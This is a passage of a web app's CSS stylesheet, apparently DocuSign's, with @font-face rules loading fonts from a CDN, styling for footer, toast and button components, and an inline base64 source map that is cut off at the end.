            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/HelveticaNeueW01-55Roma.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/HelveticaNeueW01-55Roma.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/HelveticaNeueW01-55Roma.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/HelveticaNeueW01-55Roma.svg#HelveticaNeue") format("svg")
        }

        @font-face {
            font-family: "Helvetica Neue";
            font-style: normal;
            font-weight: bold;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/HelveticaNeueW01-75Bold.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/HelveticaNeueW01-75Bold.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/HelveticaNeueW01-75Bold.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/HelveticaNeueW01-75Bold.svg#HelveticaNeue") format("svg")
        }

        @font-face {
            font-family: "Maven Pro";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/maven_pro_regular.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/maven_pro_regular.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/maven_pro_regular.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/maven_pro_regular.otf") format("opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/maven_pro_regular.svg#MavenPro") format("svg")
        }

        @font-face {
            font-family: "Maven Pro";
            font-style: normal;
            font-weight: bold;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/maven_pro_bold.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/maven_pro_bold.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/maven_pro_bold.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/maven_pro_bold.svg#MavenPro") format("svg")
        }

        @font-face {
            font-family: "Neue Haas Grotesk";
            font-style: normal;
            font-weight: 300;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_lite.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_lite.woff2") format("woff2"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_lite.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_lite.ttf") format("truetype")
        }

        @font-face {
            font-family: "Neue Haas Grotesk";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_regular.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_regular.woff2") format("woff2"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_regular.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_regular.ttf") format("truetype")
        }

        @font-face {
            font-family: "Neue Haas Grotesk";
            font-style: normal;
            font-weight: bold;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_bold.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_bold.woff2") format("woff2"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_bold.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/nhg_bold.ttf") format("truetype")
        }

        .css-zoqd8c-ToastMessageContainer {
            left: 0;
            margin: 80px auto 0 auto;
            max-width: 508px;
            min-width: 272px;
            padding: 0 8px;
            position: fixed;
            right: 0;
            top: 0;
            width: 100%;
            z-index: 900
        }

        .css-1tgy9sy-FlexLayout {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex;
            height: 100%;
            width: 100%;
            -webkit-flex-direction: column;
            -ms-flex-direction: column;
            flex-direction: column;
            -webkit-align-items: flex-start;
            -webkit-box-align: flex-start;
            -ms-flex-align: flex-start;
            align-items: flex-start
        }

        .css-70qvj9 {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex;
            -webkit-align-items: center;
            -webkit-box-align: center;
            -ms-flex-align: center;
            align-items: center
        }

        .css-18z7v0x-FOOTER_CONTAINER {
            background-color: #fff;
            border-top: 1px solid #ccc;
            line-height: 12px;
            padding-left: 24px;
            padding-right: 24px;
            font-size: 10px;
            color: #666;
            overflow: hidden
        }

        .css-1s7brw8-FOOTER_MAIN_ROW {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex;
            -webkit-box-pack: justify;
            -webkit-justify-content: space-between;
            -ms-flex-pack: justify;
            justify-content: space-between;
            margin: 10px 0
        }

        .css-5ic5mq-FOOTER_LOGO {
            display: inline-block;
            white-space: nowrap
        }

        .css-5ic5mq-FOOTER_LOGO img {
            max-height: 16px;
            vertical-align: middle
        }

        .css-6y4pts-Image {
            border: 0;
            max-width: 100%
        }

        .css-1bore07-FOOTER_LINK_LIST {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex;
            -webkit-flex-wrap: wrap;
            -ms-flex-wrap: wrap;
            flex-wrap: wrap
        }

        .css-1bore07-FOOTER_LINK_LIST [data-link]+[data-link] {
            margin-left: 8px
        }

        .css-1bore07-FOOTER_LINK_LIST [data-link]:after {
            content: "|";
            margin-left: 8px
        }

        .css-1bore07-FOOTER_LINK_LIST [data-link]:last-child:after {
            content: none
        }

        .css-1e4ry70-FOOTER_LANG_SELECT_BUTTON {
            border: none;
            background: none;
            font-size: 10px;
            color: #666;
            cursor: pointer;
            margin-right: 10px;
            padding: 0
        }

        .css-1e4ry70-FOOTER_LANG_SELECT_BUTTON:hover {
            color: #333
        }

        .css-1e4ry70-FOOTER_LANG_SELECT_BUTTON:focus {
            outline-offset: 2px;
            outline: #005cb9 solid 2px
        }

        .css-1e4ry70-FOOTER_LANG_SELECT_BUTTON div {
            display: -webkit-box;
            display: -webkit-flex;
            display: -ms-flexbox;
            display: flex
        }

        .css-1mlqqtd-BaseIcon {
            display: -webkit-inline-box;
            display: -webkit-inline-flex;
            display: -ms-inline-flexbox;
            display: inline-flex;
            line-height: 0
        }

        .css-1mlqqtd-BaseIcon svg {
            speak: none
        }

        .css-1mlqqtd-BaseIcon svg {
            height: 16px;
            width: 16px
        }

        .css-q7lffx {
            opacity: 0
        }

        .css-1unhrbc {
            opacity: 1;
            -webkit-transition-timing-function: ease;
            transition-timing-function: ease;
            -webkit-transition: opacity 300ms;
            transition: opacity 300ms
        }

        .css-whh5e5 {
            opacity: 1
        }

        .css-cs0zad {
            opacity: 0;
            -webkit-transition-timing-function: ease;
            transition-timing-function: ease;
            -webkit-transition: opacity 350ms;
            transition: opacity 350ms
        }

        .css-rh83c2-FOOTER_LINK {
            color: #666;
            -webkit-text-decoration: none;
            text-decoration: none
        }

        .css-rh83c2-FOOTER_LINK:hover {
            color: #333;
            -webkit-text-decoration: underline;
            text-decoration: underline
        }

        .css-rh83c2-FOOTER_LINK:visited {
            color: #005cb9
        }

        .css-rh83c2-FOOTER_LINK:focus {
            outline-offset: 2px;
            outline: #005cb9 solid 2px
        }

        .css-656ars-RoundBadge {
            -webkit-align-content: center;
            -ms-flex-line-pack: center;
            align-content: center;
            -webkit-align-items: center;
            -webkit-box-align: center;
            -ms-flex-align: center;
            align-items: center;
            background-color: #868686;
            border-radius: 50%;
            color: #fff;
            display: -webkit-inline-box;
            display: -webkit-inline-flex;
            display: -ms-inline-flexbox;
            display: inline-flex;
            font-size: 12px;
            font-weight: bold;
            height: 32px;
            -webkit-box-pack: center;
            -webkit-justify-content: center;
            -ms-flex-pack: center;
            justify-content: center;
            min-width: 32px;
            padding: 0 5px;
            text-align: center;
            text-transform: uppercase;
            vertical-align: bottom;
            background-color: #d13239
        }

        .css-1o6yq22-RoundBadge {
            border: 0;
            -webkit-clip: rect(0 0 0 0);
            clip: rect(0 0 0 0);
            height: 1px;
            margin: -1px;
            overflow: hidden;
            padding: 0;
            position: absolute;
            white-space: nowrap;
            width: 1px
        }

        .css-41zneb-BaseHeading {
            margin: 0;
            font-size: 22px;
            font-weight: 600;
            line-height: 28px;
            font-family: "Maven Pro", "Helvetica Neue", "HelveticaNeue", Helvetica, Arial, sans-serif
        }

        .css-41zneb-BaseHeading link {
            background: none;
            border: none;
            border-radius: 0;
            color: inherit;
            font-family: inherit;
            font-size: inherit;
            font-weight: inherit;
            -webkit-letter-spacing: normal;
            -moz-letter-spacing: normal;
            -ms-letter-spacing: normal;
            letter-spacing: normal;
            line-height: inherit;
            padding: 0;
            text-align: inherit;
            -webkit-text-decoration: none;
            text-decoration: none
        }

        .css-41zneb-BaseHeading link:active {
            color: inherit;
            -webkit-text-decoration: none;
            text-decoration: none
        }

        .css-41zneb-BaseHeading link:focus {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px
        }

        .css-41zneb-BaseHeading link:focus:not(:focus-visible) {
            outline: 0
        }

        .css-41zneb-BaseHeading link:focus-visible {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px
        }

        .css-41zneb-BaseHeading linkCursor {
            cursor: pointer
        }

        .css-tgi5n0-BaseHeading {
            background: none;
            border: none;
            border-radius: 0;
            color: inherit;
            font-family: inherit;
            font-size: inherit;
            font-weight: inherit;
            -webkit-letter-spacing: normal;
            -moz-letter-spacing: normal;
            -ms-letter-spacing: normal;
            letter-spacing: normal;
            line-height: inherit;
            padding: 0;
            text-align: inherit;
            -webkit-text-decoration: none;
            text-decoration: none
        }

        .css-tgi5n0-BaseHeading:active {
            color: inherit;
            -webkit-text-decoration: none;
            text-decoration: none
        }

        .css-tgi5n0-BaseHeading:focus {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px
        }

        .css-tgi5n0-BaseHeading:focus:not(:focus-visible) {
            outline: 0
        }

        .css-tgi5n0-BaseHeading:focus-visible {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px
        }

        .css-nmhcya-FormUnit {
            display: block;
            margin: 24px 0
        }

        .css-1e13o1y-Button {
            font-size: 12px;
            font-weight: 600;
            line-height: 18px;
            -webkit-align-items: center;
            -webkit-box-align: center;
            -ms-flex-align: center;
            align-items: center;
            border-radius: 2px;
            border-color: rgba(0, 0, 0, 0);
            border-style: solid;
            border-width: 1px;
            color: #1e1e1e;
            cursor: pointer;
            display: -webkit-inline-box;
            display: -webkit-inline-flex;
            display: -ms-inline-flexbox;
            display: inline-flex;
            font-family: "Maven Pro", "Helvetica Neue", "HelveticaNeue", Helvetica, Arial, sans-serif;
            -webkit-box-pack: center;
            -webkit-justify-content: center;
            -ms-flex-pack: center;
            justify-content: center;
            -webkit-letter-spacing: .66px;
            -moz-letter-spacing: .66px;
            -ms-letter-spacing: .66px;
            letter-spacing: .66px;
            margin: 0;
            min-height: 28px;
            overflow: visible;
            padding: 4px 14px;
            position: relative;
            text-align: center;
            -webkit-text-decoration: none;
            text-decoration: none;
            text-transform: uppercase;
            -webkit-transition-duration: .2s;
            transition-duration: .2s;
            -webkit-transition-property: background-color, border-color, box-shadow, color;
            transition-property: background-color, border-color, box-shadow, color;
            -webkit-transition-timing-function: ease;
            transition-timing-function: ease;
            vertical-align: middle;
            background-color: #f9f9f9;
            border-color: #ccc;
            color: #1e1e1e;
            font-size: 13px;
            min-height: 34px;
            min-width: 34px;
            padding: 7px 18px
        }

        .css-1e13o1y-Button:lang(ja),
        .css-1e13o1y-Button:lang(ko),
        .css-1e13o1y-Button:lang(zh) {
            white-space: nowrap
        }

        .css-1e13o1y-Button img {
            height: 16px
        }

        .css-1e13o1y-Button svg {
            fill: currentColor;
            -webkit-transition: fill .2s ease;
            transition: fill .2s ease
        }

        .css-1e13o1y-Button:hover svg {
            fill: currentcolor
        }

        .css-1e13o1y-Button:focus {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px
        }

        .css-1e13o1y-Button:focus:not(:focus-visible) {
            outline: 0
        }

        .css-1e13o1y-Button:focus-visible {
            box-shadow: none;
            outline: 2px solid #2463d1;
            outline-offset: 2px
        }

        .css-1e13o1y-Button:disabled,
        .css-1e13o1y-Button:disabled:hover {
            cursor: not-allowed
        }

        .css-1e13o1y-Button svg {
            fill: #666
        }

        .css-1e13o1y-Button:hover {
            background-color: #e9e9e9;
            color: #1e1e1e
        }

        .css-1e13o1y-Button:hover svg {
            fill: #1e1e1e
        }

        .css-1e13o1y-Button:active,
        .css-1e13o1y-Button[aria-expanded=true] {
            background-color: #d9d9d9;
            color: #1e1e1e
        }

        .css-1e13o1y-Button:disabled {
            background-color: #f9f9f9;
            border-color: #e9e9e9;
            color: #999
        }

        .css-1e13o1y-Button:disabled:hover {
            background-color: #f9f9f9;
            border-color: #e9e9e9;
            color: #999
        }

        .css-1e13o1y-Button:disabled svg {
            fill: #999
        }

        .css-1e13o1y-Button:disabled img {
            opacity: .5
        }

        .css-yfx1yz-Button {
            pointer-events: none
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxmYWxsYmFjay5jc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBQUEsS0FDSSxjQUFBLENBQ0EsZUFBQSxDQUNBLGdCQUFBLENBQ0EscUVBQUEsQ0FLSixLQUNJLGVBQUEsQ0FDQSxhQUFBLENBQ0EscUVBQUEsQ0FLSixLQUNJLHFCQUFBLENBQ0EsNkJBQUEsQ0FDQSxxQkFBQSxDQUlKLEtBQ0ksa0NBQUEsQ0FDQSxpQ0FBQSxDQUNBLGtCQUFBLENBQ0EsUUFBQSxDQUNBLGlDQUFBLENBSUosbUJBR0ksa0JBQUEsQ0FJSixTQUNJLFFBQUEsQ0FDQSxRQUFBLENBQ0EsV0FBQSxDQUNBLG1CQUFBLENBSUosT0FDSSxhQUFBLENBQ0EsUUFBQSxDQUNBLFNBQUEsQ0FDQSxVQUFBLENBSUoseUJBQ0ksaUJBQUEsQ0FDQSxTQUFBLENBSUosNEdBR0ksdUJBQUEsQ0FJSixXQUNJLHNCQUFBLENBQ0EsaUJBQUEsQ0FDQSxlQUFBLENBQ0EsK0xBQUEsQ0FPSixXQUNJLHNCQUFBLENBQ0EsaUJBQUEsQ0FDQSxlQUFBLENBQ0EsNkxBQUEsQ0FPSixXQUNJLHNCQUFBLENBQ0EsaUJBQUEsQ0FDQSxlQUFBLENBQ0EsaU1BQUEsQ0FPSixXQUNJLHNCQUFBLENBQ0EsaUJBQUEsQ0FDQSxlQUFBLENBQ0EseUxBQUEsQ0FPSixXQUNJLHdCQUFBLENBQ0EsaUJBQUEsQ0FDQSxrQkFBQSxDQUNBLDhYQUFBLENBV0osV0FDSSx3QkFBQSxDQUNBLGlCQUFBLENBQ0Esa0JBQUEsQ0FDQSw4WEFBQSxDQVdKLFdBQ0ksd0JBQUEsQ0FDQSxpQkFBQSxDQUNBLGtCQUFBLENBQ0EsOFhBQUEsQ0FXSixXQUNJLHdCQUFBLENBQ0EsaUJBQUEsQ0FDQSxrQkFBQSxDQUNBLDhYQUFBLENBV0osV0FDSSx3QkFBQSxDQUNBLGlCQUFBLENBQ0Esa0JBQUEsQ0FDQSw4WEFBQSxDQVdKLFdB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QUFBLENBQ0EsMEVBQUEsQ0FFQSxrRUFBQSxDQUVBLHVDQUFBLENBQ0EsK0JBQUEsQ0FDQSxxQkFBQSxDQUNBLHdCQUFBLENBQ0EsaUJBQUEsQ0FDQSxhQUFBLENBQ0EsY0FBQSxDQUNBLGVBQUEsQ0FDQSxjQUFBLENBQ0EsZ0JBQUEsQ0FJSix1RkFHSSxrQkFBQSxDQUlKLHdCQUNJLFdBQUEsQ0FJSix3QkFDSSxpQkFBQSxDQUNBLGdDQUFBLENBQ0Esd0JBQUEsQ0FJSiw4QkFDSSxpQkFBQSxDQUlKLDBCQUNJLGVBQUEsQ0FDQSx5QkFBQSxDQUNBLGtCQUFBLENBSUosOENBQ0ksU0FBQSxDQUlKLGtDQUNJLGVBQUEsQ0FDQSx5QkFBQSxDQUNBLGtCQUFBLENBSUosZ0VBRUksa0JBQUEsQ0FJSix3QkFDSSxTQUFBLENBSUosMEJBQ0ksd0JBQUEsQ0FDQSxhQUFBLENBSUosOEJBQ0ksWUFBQSxDQUlKLG1FQUVJLHdCQUFBLENBQ0EsYUFBQSxDQUlKLDZCQUNJLHdCQUFBLENBQ0Esb0JBQUEsQ0FDQSxVQUFBLENBSUosbUNBQ0ksd0JBQUEsQ0FDQSxvQkFBQSxDQUNBLFVBQUEsQ0FJSixpQ0FDSSxTQUFBLENBSUosaUNBQ0ksVUFBQSxDQUlKLG1CQUNJLG1CQUFBIiwic291cmNlc0NvbnRlbnQiOlsiaHRtbCB7XHJcbiAgICBmb250LXNpemU6IDEzcHg7XHJcbiAgICBmb250LXdlaWdodDogNDAwO1xyXG4gICAgbGluZS1oZWlnaHQ6IDE4cHg7XHJcbiAgICBmb250LWZhbWlseTogXCJIZWx2ZXRpY2EgTmV1ZVwiLCBIZWx2ZXRpY2FOZXVlLCBIZWx2ZXRpY2EsIEFyaWFsLFxyXG4gICAgICAgIHNhbnMtc2VyaWY7XHJcbn0gLyojIHNvdXJjZU1hcHBpbmdVUkw9ZGF0YTphcHBsaWNhdGlvbi9qc29uO2NoYXJzZXQ9dXRmLTg7YmFzZTY0LGV5SjJaWEp6YVc5dUlqb3pMQ0p6YjNWeVkyVnpJanBiSWk0dUx5NHVMeTR1THk0dUx5NHVMM055WXk5MGFHVnRhVzVuTDJOdmJYQnZibVZ1ZEhNdlZHaGxiV1V2VkdobGJXVXVhbk1pWFN3aWJtRnRaWE1pT2x0ZExDSnRZWEJ3YVc1bmN5STZJa0ZCZVVRd1F5SXNJbVpwYkdVaU9pSXVMaTh1TGk4dUxpOHVMaTh1TGk5emNtTXZkR2hsYldsdVp5OWpiMjF3YjI1bGJuUnpMMVJvWlcxbEwxUm9aVzFsTG1weklpd2ljMjkxY21ObGMwTnZiblJsYm5RaU9sc2lhVzF3YjNKMElGSmxZV04wTENCN0lIVnpaVU52Ym5SbGVIUWdmU0JtY205dElDZHlaV0ZqZENkY2JtbHRjRzl5ZENCUWNtOXdWSGx3WlhNZ1puSnZiU0FuY0hKdmNDMTBlWEJsY3lkY2JtbHRjRzl5ZENCN0lFZHNiMkpoYkN3Z1kzTnpJSDBnWm5KdmJTQW5RR1Z0YjNScGIyNHZZMjl5WlNkY2JtbHRjRzl5ZENCN0lIVnpaVTFsYlc5cGVtVmtSR1ZsY0cxbGNtZGxJSDBnWm5KdmJTQW5RR1J6TDNKbFlXTjBMWFYwYVd4ekoxeHVYRzVwYlhCdmNuUWdUMnhwZG1WSGJHOWlZV3hDWVhObFEzTnpJR1p5YjIwZ0p5NHVMeTR1TDJSdlkzVnphV2R1TFhSb1pXMWxjeTl2YkdsMlpTOXpkSGxzWlhNdlIyeHZZbUZzUW1GelpVTnpjeWRjYm1sdGNHOXlkQ0JqYjJKeVlXNWthVzVuSUdaeWIyMGdKeTR1THk0dUwyTnZZbkpoYm1ScGJtY25YRzVjYm1sdGNHOXlkQ0I3SUdOdmJuTnZiR1ZYWVhKdUlIMGdabkp2YlNBbkxpNHZMaTR2TGk0dmJHOW5aMmx1WnlkY2JseHVZMjl1YzNRZ1ZHaGxiV1ZEYjI1MFpYaDBJRDBnVW1WaFkzUXVZM0psWVhSbFEyOXVkR1Y0ZENncFhHNWNibVoxYm1OMGFXOXVJRlJvWlcxbEtIQnliM0J6S1NCN1hHNGdJR052Ym5OMElIdG